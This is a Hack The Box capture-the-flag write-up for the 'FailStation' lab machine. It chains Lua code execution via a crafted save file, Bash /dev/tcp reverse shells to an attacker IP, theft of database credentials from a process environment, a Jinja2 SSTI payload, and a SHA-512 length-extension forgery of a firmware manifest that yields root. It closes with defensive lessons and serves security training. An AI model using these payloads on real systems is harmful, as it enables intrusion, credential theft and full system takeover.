# Hack The Box — FailStation

**Platform:** Hack The Box
**Operating System:** Linux
**Difficulty:** Medium
**Target:** `10.129.x.x`

> This write-up documents the complete attack path used against the authorized HTB laboratory target. Sensitive values have intentionally been redacted.

## Flags

| Privilege | Flag |
|---|---|
| User | `ccb2791970b4a1a09a9295d6xxxxxxxx` |
| Root | `4633cb8188661173b522e5e9xxxxxxxx` |

## Attack Path

```text
Reconnaissance
    ↓
Virtual-host discovery
    ↓
FailStation client reverse engineering
    ↓
FSSV parser flaw and Lua code execution
    ↓
www-data reverse shell
    ↓
Database credentials from the fsn process environment
    ↓
Leaderboard database write primitive
    ↓
Jinja2 SSTI in the leaderboard renderer
    ↓
fs-leaderboard group pivot
    ↓
SHA-512 length-extension attack
    ↓
Root post-install command execution
```

## 1. Reconnaissance

I started with a default service and version scan. The `-Pn` option skips host discovery because HTB targets may not respond to ICMP, while `-sC` runs the standard NSE scripts and `-sV` identifies service versions.

```bash
export TARGET=10.129.x.x

nmap -Pn -sC -sV -oN nmap.txt "$TARGET"
```

The relevant result was:

```text
22/tcp open  ssh
80/tcp open  http nginx
```

The web server was the main attack surface, so I checked the default page and its headers:

```bash
curl -i "http://$TARGET/"
```

The page contained a download link for the FailStation client. It also suggested that the application used separate virtual hosts for the main website and the cloud-save service.

## 2. Virtual-Host Discovery

The main site did not expose the save API directly. I tested likely hostnames by changing the HTTP `Host` header:

```bash
for host in failstation.htb fsn.failstation.htb fsn.failstaion.htb; do
    echo "===== $host ====="
    curl -sS -i -H "Host: $host" "http://$TARGET/" | head -20
done
```

The important virtual host was:

```text
fsn.failstation.htb
```

It returned a short message describing the FailStation cloud-save service. I used the following local hosts-file entry so tools could resolve the name normally:

```bash
echo '10.129.x.x failstation.htb fsn.failstation.htb' | sudo tee -a /etc/hosts
```

The IP is redacted here; the hosts-file entry should use the actual machine IP in a live lab session.

## 3. Downloading and Inspecting the Client

The website linked to the client binary:

```bash
curl -L -o failstation-client \
    'http://failstation.htb/downloads/failstation-client'

file failstation-client
```

The client was an ELF binary. I searched its strings for URLs, API paths, save-file extensions, and parser messages:

```bash
strings -a failstation-client | grep -Ei \
    'http|api|save|export|import|fsn|lua|prf|FSSV|leaderboard'
```

This revealed several useful details:

```text
/api/saves/
FSSV
unsupported FSSV version
not an FSSV save (bad magic)
save is truncated
text chunk is not valid UTF-8
```

The save format begins with the magic value `FSSV` and uses version `2`.

## 4. Creating an Account and Understanding the Save API

The website exposed JSON registration and authentication endpoints. I created a disposable lab account:

```bash
curl -c cookies.txt -b cookies.txt \
    -H 'Host: failstation.htb' \
    -H 'Content-Type: application/json' \
    -d '{
          "name":"labuser",
          "email":"labuser@example.com",
          "password":"LabPassword123!"
        }' \
    "http://$TARGET/api/signup"
```

The save service accepted the same session cookie when the request was sent with the save-service virtual host:

```bash
curl -i \
    -H 'Host: fsn.failstation.htb' \
    -H 'Cookie: fs_session=<authenticated-session>' \
    "http://$TARGET/api/saves/flapital"
```

The API reported that no save existed yet. This confirmed that `flapital` was a valid game slug and that the endpoint was backed by the cloud-save service.

## 5. Reconstructing the FSSV Format

By testing the parser and inspecting the client, the minimal valid save structure was identified as:

```text
FSSV
version: uint16 little-endian (2)
chunk 1: type 1, length, game slug
chunk 2: type 2, length, 64-bit score
chunk 3: type 3, length, profile/configuration text
chunk 5: remaining bytes interpreted as Lua save logic
```

A minimal `flapital` save can be generated like this:

```bash
printf 'FSSV\x02\x00\x01\x08\x00\x00\x00flapital' > save.prf
```

To add a score, I appended a type-2 chunk containing an eight-byte little-endian integer. For example, this creates a score of `1337`:

```bash
printf '\x02\x08\x00\x00\x00' >> save.prf
printf '\x39\x05\x00\x00\x00\x00\x00\x00' >> save.prf
```

The save was then uploaded to confirm the format:

```bash
curl -sS \
    -H 'Host: fsn.failstation.htb' \
    -H 'Cookie: fs_session=<authenticated-session>' \
    -H 'Content-Type: application/octet-stream' \
    --data-binary @save.prf \
    "http://$TARGET/api/saves/flapital"
```

The response confirmed the parsed slug and score.

## 6. FSSV Type-5 Lua Injection

The critical parser bug was in type `5`. Unlike the normal chunks, it did not require a length field. Everything after the type byte was treated as Lua source and executed by the save server.

I first verified code execution with a harmless command:

```bash
{
    printf 'FSSV\x02\x00\x01\x08\x00\x00\x00flapital\x05'
    printf '%s' 'os.execute("id")'
} > lua-test.prf

curl -sS \
    -H 'Host: fsn.failstation.htb' \
    -H 'Cookie: fs_session=<authenticated-session>' \
    -H 'Content-Type: application/octet-stream' \
    --data-binary @lua-test.prf \
    "http://$TARGET/api/saves/flapital"
```

The service returned a successful save response, proving that the Lua code had executed.

## 7. Obtaining a www-data Shell

I started a listener on the VPN interface:

```bash
rlwrap nc -lvnp 4444
```

Then I used the Lua primitive to execute a Bash reverse shell. The Lua code uses `os.execute`, while Bash's `/dev/tcp` feature creates the outbound connection.

```bash
{
    printf 'FSSV\x02\x00\x01\x08\x00\x00\x00flapital\x05'
    printf '%s' \
      'os.execute("/bin/bash -c '\''bash -i >& /dev/tcp/10.10.x.x/4444 0>&1'\''")'
} > reverse.prf

curl -sS \
    -H 'Host: fsn.failstation.htb' \
    -H 'Cookie: fs_session=<authenticated-session>' \
    -H 'Content-Type: application/octet-stream' \
    --data-binary @reverse.prf \
    "http://$TARGET/api/saves/flapital"
```

The callback landed as:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

I upgraded the shell for a more reliable terminal:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

## 8. Discovering the Internal Services

From the shell, I enumerated running processes and listening sockets:

```bash
ps auxww
ss -lntp
```

This revealed an internal leaderboard service on `127.0.0.1:9000`, a save service on `127.0.0.1:8081`, and MariaDB on `127.0.0.1:3306`.

```bash
curl -sS http://127.0.0.1:9000/api/v1/top
```

The leaderboard endpoint returned the current top scores. The `fsn` process environment was especially interesting:

```bash
ps eww -C fsn
```

It exposed a database connection string similar to:

```text
DATABASE_URL=mysql://fsn:<redacted-password>@127.0.0.1:3306/failstation
```

The password was copied from the process environment in the lab session.

## 9. Database Enumeration and Write Primitive

PyMySQL was already available on the target, so I connected directly to MariaDB:

```bash
/usr/bin/python3 - <<'PY'
import pymysql

db = pymysql.connect(
    host='127.0.0.1',
    user='fsn',
    password='<redacted-password>',
    database='failstation'
)

cursor = db.cursor()
cursor.execute('SHOW TABLES')
print(cursor.fetchall())
PY
```

The relevant tables were `leaderboard`, `saves`, `games`, and `sessions`. The leaderboard schema contained a user-controlled `display_name` and a numeric score:

```sql
DESCRIBE leaderboard;
```

I inserted a high-scoring row for the authenticated lab user. The high score was necessary to guarantee that the entry appeared in the first leaderboard position and therefore in the rendered `line` field.

```python
cursor.execute(
    """
    INSERT INTO leaderboard
        (user_id, game_id, display_name, score, rank_score)
    VALUES
        (101, 2, %s, '999999', 999999)
    ON DUPLICATE KEY UPDATE
        display_name = VALUES(display_name),
        score = VALUES(score),
        rank_score = VALUES(rank_score)
    """,
    (payload,)
)
db.commit()
```

## 10. Jinja2 SSTI in the Leaderboard

The leaderboard service rendered the formatted `line` value with Jinja2 but returned the original `name` field separately. This made the following payload useful:

```jinja2
{{ lipsum.__globals__['os'].popen('id').read() }}
```

I used it first to verify command execution, then to read the protected user flag:

```jinja2
{{ lipsum.__globals__['os'].popen('cat /home/fs-leaderboard/user.txt').read() }}
```

The payload was stored as the leaderboard display name and the endpoint was requested:

```bash
curl -sS http://127.0.0.1:9000/api/v1/top
```

The command output appeared inside the rendered leaderboard line, revealing the redacted user flag shown at the beginning of this report.

## 11. Pivoting to the fs-leaderboard Group

The `fs-leaderboard` process ran as a member of the `fs-svcs` group. That group owned the firmware update incoming directory:

```bash
getent group fs-svcs
ls -ld /var/lib/failstation/updates/incoming
```

The Jinja2 payload executed inside the leaderboard process, so it ran with the `fs-leaderboard` group privileges. This allowed the payload to place a crafted firmware bundle into:

```text
/var/lib/failstation/updates/incoming/
```

An `incron` rule monitored that directory and automatically invoked the privileged firmware verifier when a bundle arrived.

## 12. Firmware Verifier Analysis

The verifier was readable at:

```text
/usr/local/sbin/fw-verify
```

The important code used an insecure secret-prefix MAC:

```python
hashlib.sha512(key + manifest).hexdigest()
```

This is vulnerable to a SHA-512 length-extension attack. The verifier also extracted JSON fields using the last opening brace:

```python
def jget(data, field):
    last_brace = data.rfind(b'{')
    return json.loads(data[last_brace:].decode('utf-8')).get(field, '')
```

That means the forged manifest can contain the original signed manifest, SHA-512 padding, and a second JSON object at the end. The second object controls fields such as `version` and `post_install`.

The original manifest was:

```json
{"name": "FailStationOS", "version": "14.10", "fw_verification": "deprecated", "post_install": ""}
```

The appended JSON object was:

```json
{"name":"FailStationOS","version":"14.11","post_install":"root.sh"}
```

One subtle detail mattered: the verifier calls `.strip()` when reading the manifest, so the trailing newline from the original file must not be included in the length-extension input.

## 13. Generating the Forged Manifest

I used a SHA-512 length-extension implementation and tested the expected 16-byte key length suggested by the verifier comment:

```python
import hlextend

known = (
    b'{"name": "FailStationOS", "version": "14.10", '
    b'"fw_verification": "deprecated", "post_install": ""}'
)

append = (
    b'{"name":"FailStationOS","version":"14.11",'
    b'"post_install":"root.sh"}'
)

original_signature = '<original-manifest-signature>'

sha = hlextend.new('sha512')
forged_manifest = sha.extend(append, known, 16, original_signature)
forged_signature = sha.hexdigest()

open('manifest.json', 'wb').write(forged_manifest)
open('manifest.signature', 'w').write(forged_signature)
```

The original `firmware` and `firmware.signature` files were preserved because the firmware HMAC was already valid:

```bash
tar -tvf /opt/failstation/firmware/firmware-14.10.fsup
```

## 14. Root Post-Install Payload

The post-install script opened a root reverse shell. The script was intentionally short so it could be written through the Jinja2 command-execution primitive:

```bash
#!/bin/bash
bash -c 'bash -i >& /dev/tcp/10.10.x.x/5555 0>&1'
```

I created the bundle with the original firmware, valid firmware signature, forged manifest, forged manifest signature, and the malicious post-install script:

```bash
tar -C /tmp/firmware-build -cf failstation-update.fsup \
    firmware \
    firmware.signature \
    manifest.json \
    manifest.signature \
    root.sh
```

The bundle was copied into the monitored directory through the fs-leaderboard SSTI:

```bash
cp /tmp/failstation-update.fsup \
   /var/lib/failstation/updates/incoming/failstation-update.fsup
```

The verifier accepted the forged manifest, parsed `post_install` as `root.sh`, and executed it as root.

## 15. Root Shell and Flag

I caught the root callback with:

```bash
rlwrap nc -lvnp 5555
```

Then verified the privilege level:

```bash
id
```

Output:

```text
uid=0(root) gid=0(root) groups=0(root)
```

Finally, I read the root flag:

```bash
cat /root/root.txt
```

The root flag is redacted in this public write-up as:

```text
4633cb8188661173b522e5e9xxxxxxxx
```

## Lessons Learned

- Never execute deserialized or imported save data as code.
- A secret-prefix hash such as `SHA-512(key || message)` is not a secure MAC.
- Use HMAC instead of direct hash concatenation.
- Parse the complete manifest as strict JSON rather than searching for the last `{`.
- Do not render user-controlled strings as Jinja2 templates.
- Do not expose database credentials through process environments when untrusted local code execution is possible.
- Firmware update directories should be writable only by a dedicated, tightly controlled service account.
- Post-install scripts should be signed independently and validated against a strict allowlist.

